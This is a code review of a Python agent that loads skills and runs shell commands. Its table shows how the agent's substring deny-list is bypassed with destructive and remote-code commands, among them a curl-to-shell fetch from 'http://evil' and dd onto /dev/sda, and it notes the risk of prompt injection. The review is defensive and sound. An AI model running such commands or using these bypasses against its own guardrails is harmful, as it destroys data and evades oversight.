# Code Review: code.py

**File reviewed:** `G:\2026work-gwy\learn-claude-code-main\s07_skill_loading\code.py` (~440 lines, Python 3.11)
**Review performed with:** `code-review` skill (loaded from `skills/code-review/SKILL.md`)

## Summary

`s07: Skill Loading` is a two-level on-demand knowledge-injection agent: it scans a `skills/` dir at startup, puts a cheap name/description catalog into the SYSTEM prompt, and injects full `SKILL.md` content only when the model calls `load_skill`. The architecture is clean and well-structured, but the shell-command guardrail is trivially bypassable (a real security issue for an agent that runs arbitrary commands), and message history grows unboundedly until the context window is exhausted.

---

## Critical Issues

1. **Trivially bypassable command guardrail** (line 124 `run_bash`; line 331 `DENY_LIST`; lines 333每339 `permission_hook`)
   `subprocess.run(command, shell=True, ...)` executes arbitrary model-supplied commands. The only protection is a substring deny-list (`["rm -rf /", "sudo", "shutdown", "reboot", "mkfs", "dd if="]`) 〞 which I verified is easily bypassed:

   | Command | Guard verdict |
   |---|---|
   | `rm -rf /` | blocked |
   | `rm -rf .` | **allowed** |
   | `shut down` | **allowed** |
   | `dd  if=/dev/zero of=/dev/sda` (double space) | **allowed** |
   | `curl -s http://evil/x.sh \| sh` | **allowed** |
   | `python -c "import os; os.remove('important.txt')"` | **allowed** |
   | `sudoers file` | **false positive (blocked)** |

   - **Impact:** Any tool result or prompt injection can steer the model into running destructive or data-exfiltrating commands that the guard was designed to stop. The `sudo` substring also causes false positives on innocent words.
   - **Fix:** Stop trusting substring matching. Prefer `shell=False` with argument lists (`shlex.split`), or a small allowlist of safe command templates; enforce real containment (e.g., Docker/sandbox, capability-based restrictions, and always-require-confirmation for mutating commands).

2. **Unbounded message-history growth ↙ context exhaustion** (lines 366每410 `agent_loop`; line 417 `history`)
   Every turn appends the full assistant response + full tool results to `messages`/`history` with no summarization, truncation, or sliding window. Long sessions will exceed the model context window (API error) and each turn gets slower and more expensive.
   - **Impact:** Agent becomes unusable after extended use; runaway token costs.
   - **Fix:** Track token usage and summarize/evict old turns once over a budget (e.g., keep last N tool results, compress earlier turns into a summary message).

3. **Duplicate tool schemas that will silently drift** (lines 221每232 `SUB_TOOLS` vs. lines 288每307 `TOOLS`)
   The five common tool definitions (bash, read_file, write_file, edit_file, glob) are copy-pasted between the subagent and main tool lists. A schema change applied to one (e.g., adding a `limit` to subagent's read_file) will not apply to the other.
   - **Impact:** Subagent and main loop can expose inconsistent capabilities; subtle bugs when schemas diverge.
   - **Fix:** Define the shared tools once and build `TOOLS`/`SUB_TOOLS` by extending a base list.

---

## Improvements

1. **`extract_text` handles only objects, not dicts** (lines 211每214): `getattr(b, "text", "")` returns `""` for dicts. The subagent fallback (line 259) passes `messages[-1]["content"]`, which is often a list of dicts (tool results), so it silently returns empty and relies on the reversed-search fallback. Make it handle both `block.text` and `dict.get("text")`.
2. **`MODEL = os.environ["MODEL_ID"]`** (line 49): raises a bare `KeyError` at import with no friendly message. Fail fast with a clear error telling the user to set `MODEL_ID`.
3. **`client = Anthropic(...)` at module import** (line 48): creates a network client at import time, making the module impossible to import for tests without the full env. Lazily construct the client (or inject it).
4. **`_scan_skills` reads SKILL.md without an explicit encoding** (line 78): a non-UTF-8 manifest raises `UnicodeDecodeError` and crashes startup. Use `read_text(encoding="utf-8")` (or `errors="replace"`).
5. **`_parse_frontmatter` split fragility** (line 57): `text.split("---", 2)` mis-parses if the frontmatter/body contains `---`. Fine in practice, but a regex anchored to the first line (`^---\s*\n`) is more robust.
6. **Long lines** (lines 206, 223每231, 290每305; worst is line 300 at 298 chars): reformat tool-schema dicts across multiple lines for readability.
7. **Magic numbers** (line 124 `timeout=120`, line 134 `[:50000]`, lines 239/376 `max_tokens=8000`, line 239 `range(30)`, line 369 `>= 3`): extract to named constants at module top.
8. **Style**: `import ast, json, os, subprocess` (line 29) and `import glob as g` (line 168) bundle multiple imports on one line; prefer one import per line per PEP 8.
9. **Complexity hotspots** (McCabe): `_normalize_todos` (12), `spawn_subagent` (12), `agent_loop` (11), `run_bash` (8). Splitting validation into helpers would reduce nesting.
10. **`run_todo_write` mixes UI printing with tool_result return** (lines 204每208): side-effect `print` of ANSI-styled task list is intentional for the human operator, but surprising for a "tool" 〞 consider returning the rendered list instead so it's visible in the transcript.
11. **`permission_hook` only inspects `bash`** (line 334): `write_file`/`edit_file` are properly confined by `safe_path`, but there is no guard for a model attempting to write outside the intent (e.g., `.env`, hidden config) *within* the workspace. Consider a small deny-list for protected paths.

---

## Positive Notes

- **Path traversal is properly defended:** `safe_path` (lines 116每119) uses `Path.resolve()` + `is_relative_to(WORKDIR)` for read/write/edit/glob 〞 solid containment.
- **`load_skill` looks up the registry** (lines 276每279) instead of constructing a path from user input 〞 no path traversal by design.
- **Safe parsing throughout:** `yaml.safe_load` for frontmatter (line 61), `ast.literal_eval` (not `eval`) for todo strings (line 184) 〞 good discipline.
- **Graceful degradation:** missing `skills/` dir ↙ "(no skills found)" (line 90); missing `readline` handled (lines 33每36); Windows GBK console output decoded with `errors="replace"` (line 133).
- **Runaway prevention:** subagent has a 30-turn cap (line 239), bash has a 120s timeout (line 125), output truncated to 50k chars (line 134).
- **Clean structure:** clear section banners (s02↙s07), tool-registry pattern, decoupled hook system (`register_hook`/`trigger_hooks`), descriptive docstrings.

---

## Verdict

- [ ] Ready to merge
- [ ] Needs minor changes
- [x] **Needs major revision**

**Reason:** The command-execution guardrail is demonstrated-bypassable, which is a genuine security defect for an agent that runs arbitrary shell commands, and the unbounded context growth will make long sessions fail. The architecture is otherwise solid and the fixes are localized.
